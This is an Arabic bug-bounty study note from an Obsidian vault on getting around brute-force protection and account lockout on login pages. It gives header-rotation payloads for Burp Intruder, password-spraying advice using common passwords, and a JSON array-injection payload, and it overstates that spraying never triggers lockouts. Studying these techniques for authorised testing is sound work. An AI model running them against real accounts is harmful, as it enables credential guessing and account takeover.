> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[03-authentication-workflow/README|🔐 المصادقة والجلسات]] / [[03-authentication-workflow/02-login-and-sessions/README|📁 02-login-and-sessions]]

---

# 🔨 تخمين كلمة المرور وتجاوز قفل الحساب (Brute-Force & Lockout Bypass)

> **المرحلة**: 03.2 | **الخطورة**: Medium / High | **متوسط المكافأة**: $500 - $2,500

---

## ⚡ طرق تجاوز حماية التخمين (Rate Limiting & Account Lockout)

### 1. تدوير الترويسات (IP Rotation Headers)
أضف ترويسة مختلفة في كل طلب عبر Burp Intruder:
```http
X-Forwarded-For: 127.0.0.§1§
X-Real-IP: 192.168.1.§1§
Client-IP: 10.0.0.§1§
```

### 2. التخمين المتقاطع لكلمات المرور (Password Spraying)
بدلاً من تجربة 10,000 كلمة سر على مستخدم واحد وقفل حسابه:
- جرب كلمة سر واحدة شائعة مثل `Company2026!` أو `Welcome123` على 500 اسم مستخدم مختلف! لا يوجد نظام حماية يقفل الحسابات بهذه الطريقة.

### 3. حقن مصفوفات في JSON (Array Injection Bypass)
إذا كانت نقطة الدخول تقبل JSON، جرب إرسال كلمة المرور كمصفوفة:
```json
{
  "username": "victim",
  "password": ["Pass1", "Pass2", "Pass3", "Pass4"]
}
```
في بعض منصات Node.js و Python، قد يقوم السيرفر باختبار كل العناصر في طلب واحد أو ينهار ويعطي تجاوزاً.
